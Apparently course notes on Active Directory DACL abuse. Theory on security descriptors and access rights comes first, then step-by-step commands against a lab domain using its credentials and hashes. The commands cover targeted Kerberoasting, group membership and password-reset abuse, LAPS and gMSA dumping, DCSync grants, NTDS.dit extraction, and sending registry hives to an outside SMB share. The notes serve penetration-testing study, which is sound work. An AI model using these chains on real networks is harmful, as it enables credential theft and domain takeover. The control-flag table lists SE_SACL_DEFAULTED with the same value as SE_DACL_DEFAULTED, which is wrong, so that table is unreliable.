# DACL Attacks I
## DACLs Overview
Every securable object in Windows has two things that govern who can do what with it: a **token** (held by the caller, representing their identity and privileges) and a **security descriptor** (attached to the object, defining its access rules). When a thread tries to access an object, the Security Reference Monitor compares the token against the security descriptor to decide allow or deny.
An **Access Control List** (ACL) — defined in [RFC 4949](https://www.rfc-editor.org/rfc/rfc4949) — is a list of permissions tied to an object. There are four broad access control categories:
- **DAC** (Discretionary Access Control) — the object owner controls who gets access
- **MAC** (Mandatory Access Control) — system-enforced labels, no owner discretion
- **RBAC** (Role-Based Access Control) — permissions tied to roles, not individuals
- **ABAC** (Attribute-Based Access Control) — access based on attributes and policies
Windows uses DAC. The DACL on an object is a collection of **Access Control Entries** (ACEs) — individual permission rules. Each ACE says "this principal can (or cannot) do this specific thing to this object." You can see these in the Security tab of any Active Directory object in ADUC.
## Security Descriptors
A security descriptor is a binary data structure attached to every securable object. It holds six fields:
- **Revision Number** — version of the Security Reference Monitor
- **Control Flags** — 16-bit flags that define how the descriptor behaves
- **Owner SID** — the object's owner
- **Group SID** — primary group (legacy POSIX holdover, rarely relevant today)
- **DACL** — who has what access
- **SACL** — audit logging rules and integrity level
The underlying C structure:
```c
typedef struct _SECURITY_DESCRIPTOR {
    UCHAR  Revision;
    UCHAR  Sbz1;
    SECURITY_DESCRIPTOR_CONTROL Control;
    PSID   Owner;
    PSID   Group;
    PACL   Sacl;
    PACL   Dacl;
} SECURITY_DESCRIPTOR, *PISECURITY_DESCRIPTOR;
```
Security descriptors come in two forms: **absolute** (pointers to separate memory locations for each component — used in-memory) and **self-relative** (everything packed into a single contiguous block — used for storage and network transfer).
### Control Flags
The 16-bit Control field uses these flags:
| Flag | Hex | Meaning |
| --- | --- | --- |
| SE_OWNER_DEFAULTED | 0x0001 | Owner SID was set by a default mechanism |
| SE_GROUP_DEFAULTED | 0x0002 | Group SID was set by a default mechanism |
| SE_DACL_PRESENT | 0x0004 | Object has a DACL |
| SE_DACL_DEFAULTED | 0x0008 | DACL was set by a default mechanism |
| SE_SACL_PRESENT | 0x0010 | Object has a SACL |
| SE_SACL_DEFAULTED | 0x0008 | SACL was set by a default mechanism |
| SE_DACL_AUTO_INHERIT_REQ | 0x0100 | Request automatic DACL inheritance propagation |
| SE_SACL_AUTO_INHERIT_REQ | 0x0200 | Request automatic SACL inheritance propagation |
| SE_DACL_AUTO_INHERITED | 0x0400 | DACL supports auto-inheritance |
| SE_SACL_AUTO_INHERITED | 0x0800 | SACL supports auto-inheritance |
| SE_DACL_PROTECTED | 0x1000 | DACL is protected from inherited ACEs |
| SE_SACL_PROTECTED | 0x2000 | SACL is protected from inherited ACEs |
| SE_SELF_RELATIVE | 0x8000 | Descriptor is in self-relative format |
Example: a Control value of `0x8014` breaks down to `SE_DACL_PRESENT | SE_SACL_PRESENT | SE_SELF_RELATIVE`.
### NULL DACL vs Empty DACL
This distinction matters. If `SE_DACL_PRESENT` is not set, or the DACL pointer is NULL, the object grants **full access to everyone**. An *empty* DACL (present but containing zero ACEs) grants **access to no one**. Opposite outcomes from what looks like a subtle difference.
### Owner Implicit Rights
The owner of an object always gets two implicit rights regardless of what the DACL says: `WriteDacl` (RIGHT_WRITE_DAC) and `ReadControl` (RIGHT_READ_CONTROL). This becomes relevant in WriteOwner abuse chains — take ownership, then you can rewrite the DACL.
### SACL vs DACL
The SACL defines *audit* rules — which access attempts get logged — and also stores the object's integrity level. The DACL defines actual *access control*. Reading the SACL requires the `SE_SECURITY_NAME` privilege. For offensive purposes, the DACL is what matters.
### ACL Structure
The ACL itself is a simple header followed by ACEs:
```c
typedef struct _ACL {
    UCHAR  AclRevision;
    UCHAR  Sbz1;
    USHORT AclSize;
    USHORT AceCount;
    USHORT Sbz2;
} ACL, *PACL;
```

## ACE Types
Every ACE starts with an `ACE_HEADER` containing the type, flags, and size. Out of nine possible ACE types in a DACL, four matter for AD attacks:
![ACE layout showing ACE size, flags, type, access mask and trailing security identifier](../images/m08_001.png)
The structure of a single ACE — a rights mask plus the SID the rights apply to
| ACE Type | What It Does |
| --- | --- |
| ACCESS_ALLOWED_ACE | Grants access to an AD object |
| ACCESS_ALLOWED_OBJECT_ACE | Grants access to a specific child object, property, or extended right (AD-specific) |
| ACCESS_DENIED_ACE | Denies access to an AD object |
| ACCESS_DENIED_OBJECT_ACE | Denies access to a specific child object or property |
The "Object" variants are AD-specific and carry two extra fields:
- **ObjectType** — a GUID identifying the child object class, property set, specific property, extended right, or validated write this ACE applies to
- **InheritedObjectType** — the type of child object that can inherit this ACE
When there's no ObjectType GUID, the ACE applies to the entire object. When there is one, it scopes the permission down to a single property or right — that's how you end up with things like "User-Force-Change-Password" being a separate right from "GenericAll."
## Viewing DACLs of AD Objects
### dsacls (Native Windows)
`dsacls.exe` is a built-in Windows binary — the CLI equivalent of the ADUC Security tab. Point it at an object's distinguished name:
```powershell
# Full DACL dump
dsacls.exe "cn=Yolanda,cn=users,dc=inlanefreight,dc=local"

# Generic form
dsacls.exe "cn=<USERNAME>,cn=users,dc=<DOMAIN>,dc=<TLD>"
```
To find a specific principal's permissions, pipe through `Select-String`:
```powershell
dsacls.exe "cn=Yolanda,cn=users,dc=inlanefreight,dc=local" | Select-String "Pedro"
```
This might return something like `Allow Pedro SPECIAL ACCESS - Reset Password`.
### PowerShell with DirectoryServices
For more granular access to the raw security descriptor, use the `System.DirectoryServices` classes:
```powershell
# Fetch the binary security descriptor from LDAP
$directorySearcher = New-Object System.DirectoryServices.DirectorySearcher('(samaccountname=Yolanda)')
$directorySearcher.SecurityMasks = [System.DirectoryServices.SecurityMasks]::Dacl -bor [System.DirectoryServices.SecurityMasks]::Owner
$binarySecurityDescriptor = $directorySearcher.FindOne().Properties.ntsecuritydescriptor[0]

# Parse it into a readable object
$parsedSecurityDescriptor = New-Object System.DirectoryServices.ActiveDirectorySecurity
$parsedSecurityDescriptor.SetSecurityDescriptorBinaryForm($binarySecurityDescriptor)

# View all ACEs
$parsedSecurityDescriptor.Access
```
Each entry in `.Access` shows the `ActiveDirectoryRights`, `ObjectType` (GUID), `IdentityReference`, and `AccessControlType` (Allow/Deny).
Filter for a specific principal:
```powershell
$parsedSecurityDescriptor.Access | Where-Object {$_.IdentityReference -like '*Pedro*'}
```

## Viewing DACLs of Processes
### AccessChk (Sysinternals)
[AccessChk](https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk) from Sysinternals shows the security descriptor on a running process:
```cmd
accesschk64.exe -p "explorer.exe" -l
```
Output includes DESCRIPTOR FLAGS, OWNER, LABEL, and individual ACE entries showing process-specific rights like `PROCESS_ALL_ACCESS`, `PROCESS_QUERY_INFORMATION`, `PROCESS_TERMINATE`, etc.
## Access Masks & Rights
The access mask in an ACE is a 32-bit value. Different bit ranges map to different right categories.
![Access mask bit layout showing generic read, write, execute, all and SACL access bits](../images/m08_002.png)
Access mask bit layout — the generic bits at the top expand into the specific rights below
### Generic Access Rights
| Display Name | Common Name | Hex Value | Interpretation |
| --- | --- | --- | --- |
| GenericAll | GA / RIGHT_GENERIC_ALL | 0x10000000 | Full control — create/delete children, read/write all properties, all extended rights. Equivalent to DE\|RC\|WD\|WO\|CC\|DC\|DT\|RP\|WP\|LC\|LO\|CR\|VW |
| GenericExecute | GX / RIGHT_GENERIC_EXECUTE | 0x20000000 | Read permissions, list container contents. Equivalent to RC\|LC |
| GenericWrite | GW / RIGHT_GENERIC_WRITE | 0x40000000 | Read permissions, write all properties, all validated writes. Equivalent to RC\|WP\|VW |
| GenericRead | GR / RIGHT_GENERIC_READ | 0x80000000 | Read permissions, read all properties, list name/contents. Equivalent to RC\|LC\|RP\|LO |
### Standard Access Rights
| Display Name | Common Name | Hex Value | Interpretation |
| --- | --- | --- | --- |
| WriteDacl | WD / RIGHT_WRITE_DAC | 0x00040000 | Modify the object's DACL |
| WriteOwner | WO / RIGHT_WRITE_OWNER | 0x00080000 | Modify the object's owner (take ownership — can't transfer to others) |
| ReadControl | RC / RIGHT_READ_CONTROL | 0x00020000 | Read the security descriptor (everything except the SACL) |
| Delete | DE / RIGHT_DELETE | 0x00010000 | Delete the object |
### Object-Specific Access Rights
| Common Name | Hex Value | Interpretation |
| --- | --- | --- |
| CR / RIGHT_DS_CONTROL_ACCESS | 0x00000100 | Perform an extended right. The ObjectType GUID identifies which one. Without a GUID, this means AllExtendedRights. |
| WP / RIGHT_DS_WRITE_PROPERTY | 0x00000020 | Write to a property or property set. GUID identifies which. No GUID = write all properties. |
| VW / RIGHT_DS_WRITE_PROPERTY_EXTENDED | 0x00000008 | Perform a validated write (also called "Self"). |
## Extended (Object-Specific) Access Rights
There are 56 extended rights in AD. Three are directly relevant to DACL attacks:
| Rights-GUID | Display Name | Common Name | What It Does |
| --- | --- | --- | --- |
| `00299570-246d-11d0-a768-00aa006e0529` | Reset Password | User-Force-Change-Password | Reset a user's password without knowing the old one |
| `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` | Replicating Directory Changes | DS-Replication-Get-Changes | Required for DCSync (paired with Get-Changes-All) |
| `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` | Replicating Directory Changes All | DS-Replication-Get-Changes-All | Required for DCSync (paired with Get-Changes) |
Both `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` are needed together for DCSync. Having just one is not enough.
## Validated Writes
Validated writes are a subset of write permissions where the system validates the data being written. Two of the five defined validated writes matter for attacks:
| Display Name | Common Name | GUID | What It Does |
| --- | --- | --- | --- |
| Add/Remove self as member | Self-Membership | `bf9679c0-0de6-11d0-a285-00aa003049e2` | Edit the `member` attribute — add or remove yourself from a group |
| Validated write to SPN | Validated-SPN | `f3a64788-5306-11d1-a9c5-0000f80367c1` | Edit the `servicePrincipalName` attribute — enables targeted Kerberoasting |
## Enumerating DACLs with dacledit.py
[dacledit.py](https://github.com/ShutdownRepo/impacket/tree/dacledit) is part of [ShutdownRepo's Impacket fork](https://github.com/ShutdownRepo/impacket). It reads, writes, backs up, and restores DACLs from Linux. Install it in a virtual environment to avoid conflicts with your system Impacket:
```bash
git clone https://github.com/ShutdownRepo/impacket -b dacledit
cd impacket
python3 -m venv .dacledit
source .dacledit/bin/activate
python3 -m pip install .
python3 examples/dacledit.py --help
```
### Flags Reference
| Flag | Description |
| --- | --- |
| `-action {read,write,remove,backup,restore}` | Operation to perform (default: read) |
| `-target NAME` | Target object by sAMAccountName |
| `-target-sid SID` | Target object by SID |
| `-target-dn DN` | Target object by distinguished name |
| `-principal NAME` | Filter results to show only this principal's ACEs |
| `-principal-sid SID` | Filter by principal SID |
| `-rights {FullControl,ResetPassword,WriteMembers,DCSync}` | Predefined right sets (default: FullControl) |
| `-rights-guid GUID` | Specify a custom right by GUID |
| `-file FILENAME` | File path for backup/restore operations |
| `-ace-type {allowed,denied}` | ACE type (default: allowed) |
| `-inheritance` | Enable CONTAINER_INHERIT_ACE and OBJECT_INHERIT_ACE flags |
| `-use-ldaps` | Use LDAPS instead of LDAP |
| `-hashes LMHASH:NTHASH` | Authenticate with an NTLM hash (Pass-the-Hash) |
| `-no-pass` | No password (for Kerberos auth) |
| `-k` | Use Kerberos authentication |
| `-aesKey KEY` | AES key for Kerberos auth |
| `-dc-ip IP` | Domain controller IP address |
Reading a user's DACL:
```bash
# Read DACLs for a specific target
python3 examples/dacledit.py -target htb-student -dc-ip 10.129.205.81 \
  inlanefreight.local/htb-student:'HTB_@cademy_stdnt!'

# Generic form
python3 examples/dacledit.py -target <TARGET> -dc-ip <DC_IP> \
  <DOMAIN>/<USER>:<PASSWORD>

# Filter to see only what a specific principal can do
python3 examples/dacledit.py -principal <ATTACKER> -target <VICTIM> -dc-ip <DC_IP> \
  <DOMAIN>/<USER>:<PASSWORD>
```

## BloodHound for DACL Analysis
[BloodHound](https://github.com/BloodHoundAD/BloodHound) collects all DACLs across the domain and correlates them into a graph database. This is where DACL enumeration really shines — manually checking every object's DACL with dsacls or PowerView would take forever.
Two key views on any node:
- **Inbound Control Rights** — who has rights over this object (inspecting the object's DACL)
- **Outbound Control Rights** — what objects this principal has rights over (every DACL across the domain that references this SID)
For a visual overview of which DACLs lead to what attacks, check [The Hacker Recipes DACL abuse mindmap](https://www.thehacker.recipes/ad/movement/dacl).
---
## Targeted Kerberoasting
Standard Kerberoasting goes after accounts that already have SPNs set. Targeted Kerberoasting flips the script: if you have write access to an account's `servicePrincipalName` attribute, you can *set* an SPN on it, request a TGS ticket, crack it offline, then remove the SPN to clean up.
Required permissions (any one of these over the target account):
- GenericAll
- GenericWrite
- WriteProperty (on the SPN attribute)
- Validated-SPN (validated write to SPN)
### Identifying the Right — Linux
```bash
python3 examples/dacledit.py -principal pedro -target Rita -dc-ip 10.129.205.81 \
  inlanefreight.local/pedro:SecuringAD01
```
Look for `WriteProperty` combined with the Validated-SPN GUID (`f3a64788-5306-11d1-a9c5-0000f80367c1`).
### Identifying the Right — Windows
```powershell
$userSID = (Get-DomainUser -Identity pedro).objectsid
Get-DomainObjectAcl -Identity rita | ?{$_.SecurityIdentifier -eq $userSID}
```
### Attacking from Linux — targetedKerberoast.py
[targetedKerberoast.py](https://github.com/ShutdownRepo/targetedKerberoast) automates the whole chain: sets the SPN, requests the TGS, grabs the hash, and removes the SPN.
```bash
# Install
git clone https://github.com/ShutdownRepo/targetedKerberoast
cd targetedKerberoast
python3 -m pip install -r requirements.txt

# Attack a specific user
python3 targetedKerberoast.py -vv -d inlanefreight.local -u pedro -p SecuringAD01 \
  --request-user rita --dc-ip 10.129.205.81

# Generic form
python3 targetedKerberoast.py -d <DOMAIN> -u <USER> -p <PASS> \
  --request-user <TARGET> --dc-ip <DC_IP>
```
Key flags:
| Flag | Description |
| --- | --- |
| `-D TARGET_DOMAIN` | Target domain (if different from auth domain) |
| `-U USERS_FILE` | File containing usernames to target |
| `--request-user USER` | Target a specific user |
| `-o OUTPUT_FILE` | Write hashes to file |
| `--only-abuse` | Only target accounts you can set SPNs on |
| `--no-abuse` | Don't modify SPNs, just enumerate |
| `--dc-host HOST` | DC hostname |
| `-k` | Use Kerberos authentication |
| `--no-pass` | No password |
| `-H HASH` | NTLM hash for PtH |
| `--aes-key KEY` | AES key for Kerberos |
If you get `KRB_AP_ERR_SKEW`, sync your clock first: `sudo ntpdate <DC_IP>`
### Attacking from Windows — PowerView
Three steps — set SPN, grab ticket, clean up:
```powershell
# Step 1: Set a fake SPN on the target
Set-DomainObject -Identity rita -Set @{serviceprincipalname='nonexistent/BLAHBLAH'} -Verbose

# Step 2: Request and extract the TGS hash
$User = Get-DomainUser Rita
$User | Get-DomainSPNTicket | Select-Object -ExpandProperty Hash

# Step 3: Remove the SPN
Set-DomainObject -Identity Rita -Clear serviceprincipalname -Verbose
```
### Cracking
```bash
# Hashcat mode 13100 for Kerberos 5 TGS-REP etype 23
hashcat -m 13100 /tmp/rita.hash /usr/share/wordlists/rockyou.txt --force
```
Verify the cracked password:
```bash
poetry run crackmapexec smb 10.129.205.81 -u rita -p Password123
```
---
## AddMembers
If you can modify a group's membership, you can add yourself (or another controlled account) to a privileged group. The required permissions over the target group:
![BloodHound showing an AddMember edge from the attacker to the Backup Operators group](../images/m08_006.png)
BloodHound rendering the AddMember edge that makes this attack possible
- GenericAll
- GenericWrite
- Self (AllExtendedRights)
- Self-Membership (validated write — GUID `bf9679c0-0de6-11d0-a285-00aa003049e2`)
### Identifying — Linux
```bash
python3 examples/dacledit.py -principal pedro -target 'Backup Operators' \
  -dc-ip 10.129.205.81 inlanefreight.local/pedro:SecuringAD01
```
If you see `Self-Membership` with the GUID above, pedro can add himself to Backup Operators.
### Identifying — Windows
```powershell
$userSID = (Get-DomainUser -Identity pedro).objectsid
Get-DomainObjectAcl -Identity 'Backup Operators' -ResolveGUIDs | ?{$_.SecurityIdentifier -eq $userSID}
```
### Abusing from Linux
You might try `net rpc` first:
```bash
# Check current membership
net rpc group members 'Backup Operators' -U inlanefreight.local/pedro%SecuringAD01 -S 10.129.205.81

# Try adding (fails with Self-Membership — NT_STATUS_ACCESS_DENIED)
net rpc group addmem 'Backup Operators' pedro -U inlanefreight.local/pedro%SecuringAD01 -S 10.129.205.81
```
`net rpc` uses SAMR, which doesn't handle Self-Membership properly. You need to go through LDAP instead. A custom Python script using `ldap3` handles it:
```bash
# Using a custom LDAP script (addusertogroup.py)
python3 addusertogroup.py -d inlanefreight.local -g "Backup Operators" \
  -a pedro -u pedro -p SecuringAD01

# Generic form
python3 addusertogroup.py -d <DOMAIN> -g "<GROUP>" -a <ADD_USER> -u <AUTH_USER> -p <PASS>
```
Make sure the DC is in `/etc/hosts` for DNS resolution.
### Abusing from Windows
Same problem — `net localgroup` (or `net group /domain`) fails with Self-Membership. Use [PowerView](https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1) instead:
```powershell
# PowerView handles Self-Membership correctly
Add-DomainGroupMember -Identity "Backup Operators" -Members pedro -Verbose

# Verify
Get-DomainGroupMember -Identity "Backup Operators"
```
After adding yourself to Backup Operators, you need to reauthenticate and launch a new elevated cmd/PowerShell window to get the `SeBackupPrivilege` and `SeRestorePrivilege` tokens.
### Backup Operators Post-Exploitation
Backup Operators can read any file on the system, including the SAM, SYSTEM, and NTDS.dit databases. This is how you turn group membership into domain admin.
#### Dumping SAM & SYSTEM Hives
```cmd
whoami /priv
reg save hklm\sam C:\users\Public\sam
reg save hklm\system C:\users\Public\system
```
#### Dumping NTDS.dit via Diskshadow
NTDS.dit is locked while the domain controller is running. Diskshadow creates a volume shadow copy to get around this.
Create a script file (`diskshadowscript.txt`):
```plaintext
set context persistent nowriters
set metadata c:\windows\temp\file.cab
set verbose on
begin backup
add volume c: alias mydrive
create
expose %mydrive% p:
end backup
```
Run it and copy the database:
```cmd
diskshadow /s C:\Users\Public\diskshadowscript.txt
robocopy /b P:\Windows\ntds\ C:\Users\Public\ ntds.dit
```
#### Remote Extraction from Linux
```bash
# Start an SMB share to receive the files
sudo smbserver.py -smb2support share .

# Use reg.py to pull registry hives remotely
reg.py inlanefreight.local/pedro:SecuringAD01@10.129.205.81 backup -o '\\10.10.14.33\share'

# Dump everything
secretsdump.py -sam SAM.save -system SYSTEM.save -ntds ntds.dit LOCAL

# Pass-the-Hash with the domain admin NTLM
psexec.py administrator@10.129.205.81 -hashes :f9ddbbd0677777796c8593ef89fb639c
```
---
## ForceChangePassword
The `User-Force-Change-Password` extended right (GUID `00299570-246d-11d0-a768-00aa006e0529`) lets you reset a user's password without knowing their current one. Any of these permissions grant it:
- GenericAll
- AllExtendedRights (CR without a specific GUID)
- User-Force-Change-Password (the specific extended right)
### Identifying — Linux
```bash
# dacledit.py will show ControlAccess with the User-Force-Change-Password GUID
python3 examples/dacledit.py -principal pedro -target yolanda -dc-ip 10.129.205.81 \
  inlanefreight.local/pedro:SecuringAD01
```
### Identifying — Windows
```powershell
$userSID = (Get-DomainUser -Identity pedro).objectsid
Get-DomainObjectAcl -Identity yolanda -ResolveGUIDs | ?{$_.SecurityIdentifier -eq $userSID}
```
With `-ResolveGUIDs`, PowerView translates the raw GUID into the human-readable name `User-Force-Change-Password`.
### BloodHound Query
```plaintext
MATCH p=((n:User {name:"PEDRO@INLANEFREIGHT.LOCAL"})-[r:ForceChangePassword|GenericAll|AllExtendedRights]->(m)) RETURN p
```
### Abusing from Linux
```bash
# Using net rpc
net rpc password yolanda Mynewpassword1 \
  -U inlanefreight.local/pedro%SecuringAD01 -S 10.129.205.81

# Generic form
net rpc password <TARGET> <NEW_PASSWORD> -U <DOMAIN>/<USER>%<PASS> -S <DC_IP>

# Alternative: rpcclient
rpcclient -U INLANEFREIGHT/pedro%SecuringAD01 10.129.205.81
setuserinfo2 yolanda 23 Mynewpassword2

# Pass-the-Hash variant using pth-toolkit
pth-net rpc password yolanda Mynewpassword1 \
  -U inlanefreight.local/pedro%aad3b435b51404eeaad3b435b51404ee:<NTLM_HASH> \
  -S 10.129.205.81
```
The [pth-toolkit](https://github.com/byt3bl33d3r/pth-toolkit) wraps standard Linux tools (`net`, `rpcclient`, `smbclient`, etc.) to accept NTLM hashes instead of plaintext passwords. Useful when you have a hash but not the cleartext.
Validate it worked:
```bash
poetry run crackmapexec ldap 10.129.205.81 -u yolanda -p Mynewpassword1
```
### Abusing from Windows
```powershell
# PowerView
Set-DomainUserPassword -Identity yolanda -AccountPassword $((ConvertTo-SecureString 'NewpasswordfromW1' -AsPlainText -Force)) -Verbose

# AD PowerShell Module
Set-ADAccountPassword yolanda -NewPassword $((ConvertTo-SecureString 'NewpasswordfromW2' -AsPlainText -Force)) -Reset -Verbose
```
---
## ReadLAPSPassword
LAPS (Local Administrator Password Solution) generates random local admin passwords and stores them in the `ms-MCS-AdmPwd` attribute on computer objects. Passwords rotate every 30 days by default. If you have read access to that attribute, you get the local admin password in cleartext.
![BloodHound showing ReadLAPSPassword edges from Pedro and the LAPS Readers group to a computer](../images/m08_009.jpeg)
ReadLAPSPassword over LAPS09 — held by Pedro directly and by the LAPS READERS group
Required permissions on the computer object:
- ReadProperty on `ms-MCS-AdmPwd`
- GenericAll
- AllExtendedRights
### BloodHound Query
```plaintext
MATCH p=((n)-[r:ReadLAPSPassword]->(m)) RETURN p
```
Note: dacledit.py won't correlate group membership to the LAPS read permission. If you're checking via dacledit, query the group that has the right, not the individual user.
### Reading LAPS Passwords — Windows
```powershell
# PowerView
Get-DomainObject -Identity LAPS09 -Properties "ms-mcs-AdmPwd",name

# AD PowerShell Module
Get-ADComputer -Identity LAPS09 -Properties "ms-mcs-AdmPwd",name

# Enumerate all LAPS-managed computers
Get-DomainComputer | Where-Object { $_."ms-mcs-AdmPwd" } |
  Select-Object name, "ms-mcs-AdmPwd"
```
### Reading LAPS Passwords — Linux
[LAPSDumper](https://github.com/n00py/LAPSDumper) pulls LAPS passwords over LDAP:
```bash
# Install
git clone https://github.com/n00py/LAPSDumper

# Dump all LAPS passwords
python3 laps.py -u rita -p Password123 -l 10.129.205.81 -d inlanefreight.local

# Target a specific computer
python3 laps.py -u rita -p Password123 -l 10.129.205.81 -d inlanefreight.local -c LAPS09

# Generic form
python3 laps.py -u <USER> -p <PASS> -l <DC_IP> -d <DOMAIN>
```
---
## ReadGMSAPassword
Group Managed Service Accounts (gMSA) have their passwords automatically generated and rotated by AD. The password is stored in the `msDS-ManagedPassword` attribute, and the list of principals that can read it is in `msDS-GroupMSAMembership`.
dacledit.py can't enumerate this permission — it's stored differently from a standard DACL. Use BloodHound.
### BloodHound Query
```plaintext
MATCH p=((n)-[r:ReadGMSAPassword]->(m)) RETURN p
```
### Reading gMSA Passwords — Linux
[gMSADumper](https://github.com/micahvandeusen/gMSADumper) extracts the NTLM hash and AES keys:
```bash
python3 gMSADumper.py -d inlanefreight.local -l 10.129.205.81 -u pedro -p SecuringAD01

# Generic form
python3 gMSADumper.py -d <DOMAIN> -l <DC_IP> -u <USER> -p <PASS>
```
Lab output shows three gMSA accounts with their hashes:
- `jenkins-dev$` — `4d8bcd4f5c70fe71beb848b4ab124e61`
- `tomcat-dev$` — `61eaf67d824f3928a8b8dc86e00f156d`
- `apache-dev$` — `69978088b44350772febdb1e3dac6f39`
Validate with NetExec/CrackMapExec:
```bash
poetry run crackmapexec ldap 10.129.205.81 -u jenkins-dev$ -H 4d8bcd4f5c70fe71beb848b4ab124e61
```
### Reading gMSA Passwords — Windows
[GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader) dumps the current and old password hashes:
```cmd
GMSAPasswordReader.exe --accountname apache-dev
```
Output includes `rc4_hmac`, `aes128_cts_hmac_sha1`, `aes256_cts_hmac_sha1`, and `des_cbc_md5` hashes for both the current and previous passwords.
#### OverPass-the-Hash with the gMSA Hash
Use [Mimikatz](https://github.com/gentilkiwi/mimikatz) to spawn a shell as the gMSA account:
```cmd
mimikatz.exe privilege::debug "sekurlsa::pth /user:apache-dev$ /domain:inlanefreight.local /ntlm:69978088B44350772FEBDB1E3DAC6F39 /run:powershell.exe" exit
```
---
## WriteDacl
WriteDacl lets you modify the DACL on a target object. If the target is the domain root, you can grant yourself DCSync rights. If it's a group, you can give yourself the ability to add members. It's one of the most powerful rights to find.
### Identifying — Windows
```powershell
# Check if luna has WriteDacl over the domain object
$userSID = ConvertTo-SID luna
Get-DomainSID | Get-DomainObjectAcl -ResolveGUIDs | ?{$_.SecurityIdentifier -eq $userSID}

# Look for: AccessMask 262144 (0x40000 = WriteDacl)
```
### Identifying — Linux
```bash
# Target the domain root by DN
python3 examples/dacledit.py -principal luna -target-dn dc=inlanefreight,dc=local \
  -dc-ip 10.129.205.81 inlanefreight.local/luna:Moon123

# Look for: WriteDACL (0x40000)
```
### Abusing WriteDacl for DCSync — Linux
```bash
# Step 1: Attempt DCSync — this will fail before we have the rights
secretsdump.py -just-dc-user krbtgt inlanefreight.local/luna:Moon123@10.129.205.81

# Step 2: Grant DCSync rights to ourselves
python3 examples/dacledit.py -principal luna -target-dn dc=inlanefreight,dc=local \
  -dc-ip 10.129.205.81 inlanefreight.local/luna:Moon123 -action write -rights DCSync
# Creates automatic backup: dacledit-20230518-130322.bak

# Step 3: Verify the new rights were applied
python3 examples/dacledit.py -principal luna -target-dn dc=inlanefreight,dc=local \
  -dc-ip 10.129.205.81 inlanefreight.local/luna:Moon123
# Should now show DS-Replication-Get-Changes and DS-Replication-Get-Changes-All

# Step 4: DCSync — now it works
secretsdump.py -just-dc-user krbtgt inlanefreight.local/luna:Moon123@10.129.205.81
```
### Abusing WriteDacl for DCSync — Windows
```powershell
# Grant DCSync with PowerView
Add-DomainObjectAcl -TargetIdentity $(Get-DomainSID) -PrincipalIdentity luna -Rights DCSync -Verbose

# DCSync with Mimikatz
mimikatz.exe "lsadump::dcsync /domain:inlanefreight.local /user:krbtgt /csv"
```
### WriteDacl on Groups
You can also use WriteDacl to grant yourself FullControl over a group, then add yourself as a member:
```bash
# Grant FullControl over the Finance group
python3 examples/dacledit.py -principal luna -target "Finance" -dc-ip 10.129.205.81 \
  inlanefreight.local/luna:Moon123 -action write

# Add ourselves to the group
python3 addusertogroup.py -d inlanefreight.local -g "Finance" -a luna -u luna -p Moon123
```
### Reverting Changes
dacledit.py creates backup files automatically. Restore the original DACL:
```bash
python3 examples/dacledit.py -principal luna -target "Finance" -dc-ip 10.129.205.81 \
  inlanefreight.local/luna:Moon123 -action restore -file dacledit-20230524-211441.bak
```
Always clean up after yourself. Leaving DCSync rights on a random account is an easy thing for defenders to spot.
---
## WriteOwner
WriteOwner lets you change who owns an object. Why does that matter? Because the owner always gets implicit `WriteDacl` and `ReadControl` rights. So the attack chain is:
- **WriteOwner** — take ownership of the target object
- **WriteDacl** (implicit as owner) — grant yourself FullControl or ResetPassword
- **Abuse** — reset password, add to groups, whatever FullControl allows
dacledit.py and PowerView will *show* WriteOwner on an object, but they won't flag the implicit WriteDacl that comes from being the owner. BloodHound does.
### Identifying
**BloodHound**:
```plaintext
MATCH p=((n:User)-[r:WriteOwner]->(m)) RETURN p
```
**Linux**:
```bash
python3 examples/dacledit.py -principal pedro -target GPOAdmin -dc-ip 10.129.205.81 \
  inlanefreight.local/pedro:SecuringAD01

# Shows: WriteOwner (0x80000)
```
**Windows**:
```powershell
$userSID = (Get-DomainUser -Identity pedro).objectsid
Get-DomainObjectAcl -Identity GPOAdmin -ResolveGUIDs | ?{$_.SecurityIdentifier -eq $userSID}

# Shows: WriteOwner in ActiveDirectoryRights
```
### Abusing from Linux
[owneredit.py](https://github.com/ShutdownRepo/impacket/tree/dacledit) (from the same ShutdownRepo Impacket fork, PR #1323) handles ownership changes:
```bash
# Step 1: Take ownership
python3 examples/owneredit.py -action write -new-owner pedro -target GPOAdmin \
  -dc-ip 10.129.205.81 inlanefreight.local/pedro:SecuringAD01

# Step 2: Grant FullControl (now possible because we're the owner)
python3 examples/dacledit.py -principal pedro -target GPOAdmin -action write \
  -rights FullControl -dc-ip 10.129.205.81 inlanefreight.local/pedro:SecuringAD01

# Step 3: Reset the password
net rpc password GPOAdmin Mynewpassword1 \
  -U inlanefreight.local/pedro%SecuringAD01 -S 10.129.205.81
```
### Abusing from Windows
```powershell
# Step 1: Take ownership
Set-DomainObjectOwner -Identity GPOAdmin -OwnerIdentity pedro -Verbose

# Step 2: Grant FullControl
Add-DomainObjectAcl -TargetIdentity GPOAdmin -PrincipalIdentity pedro -Rights All -Verbose

# Step 3: Reset password
net user GPOAdmin Tryanotherpassword123 /domain
```
PowerView's `-Rights` parameter accepts: `All` (FullControl), `ResetPassword`, `WriteMembers`, `DCSync`. For anything else, use `-RightsGUID` with the specific GUID.
